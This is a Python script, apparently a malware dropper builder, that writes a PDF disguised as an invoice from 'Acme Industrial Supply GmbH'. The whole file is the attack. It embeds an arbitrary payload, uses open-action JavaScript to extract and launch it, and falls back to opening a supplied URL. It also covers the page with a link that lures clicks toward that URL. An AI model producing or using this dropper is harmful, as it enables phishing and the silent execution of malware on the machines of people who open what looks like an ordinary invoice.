#!/usr/bin/env python3
# pdf_dropper.py <payload> <embedded-name> <fallback-url> <out.pdf>
import zlib, sys

PAYLOAD = open(sys.argv[1], "rb").read()
NAME    = sys.argv[2]
URL     = sys.argv[3]
OUT     = sys.argv[4]

JS = f'''var ok=false;
try{{ this.exportDataObject({{cName:"{NAME}", nLaunch:2}}); ok=true; }}catch(e){{}}
if(!ok) app.launchURL("{URL}", true);'''.encode()

def st(d, extra=b""):
    z = zlib.compress(d)
    return (b"<< /Length %d /Filter /FlateDecode %s>>\nstream\n" % (len(z), extra)
            + z + b"\nendstream")

TXT = (b"BT /F1 20 Tf 60 762 Td (INVOICE 0412) Tj ET "
       b"BT /F1 11 Tf 60 726 Td (Acme Industrial Supply GmbH - VAT DE811907980) Tj ET "
       b"BT /F1 11 Tf 60 704 Td (Amount due: 4.812,00 EUR - due 2026-12-19) Tj ET "
       b"BT /F1 10 Tf 60 660 Td (Click anywhere to open the invoice archive.) Tj ET")

o = {
 1:  b"<< /Type /Catalog /Pages 2 0 R /OpenAction 5 0 R /Names << /EmbeddedFiles 6 0 R >> >>",
 2:  b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
 3:  (b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] "
      b"/Resources << /Font << /F1 9 0 R >> >> /Contents 10 0 R "
      b"/AA << /O 5 0 R >> /Annots [11 0 R] >>"),
 4:  st(JS, b"/Subtype /JavaScript "),
 5:  b"<< /S /JavaScript /JS 4 0 R >>",
 6:  b"<< /Names [(%s) 7 0 R] >>" % NAME.encode(),
 7:  b"<< /Type /Filespec /F (%s) /UF (%s) /EF << /F 8 0 R >> >>" % (NAME.encode(), NAME.encode()),
 8:  st(PAYLOAD, b"/Type /EmbeddedFile /Subtype /application#2Foctet-stream "),
 9:  b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
 10: st(TXT),
 11: b"<< /Type /Annot /Subtype /Link /Rect [45 620 550 790] /Border [0 0 0] " \
     b"/A << /S /URI /URI (%s) >> >>" % URL.encode(),
}

b = bytearray(b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n")
off = {}
for n in sorted(o):
    off[n] = len(b)
    b += b"%d 0 obj\n" % n + o[n] + b"\nendobj\n"
x = len(b)
b += b"xref\n0 %d\n0000000000 65535 f \n" % (len(o) + 1)
for n in sorted(o):
    b += b"%010d 00000 n \n" % off[n]
b += b"trailer\n<< /Size %d /Root 1 0 R >>\nstartxref\n%d\n%%%%EOF\n" % (len(o) + 1, x)
open(OUT, "wb").write(b)
print("wrote", OUT, len(b), "bytes")
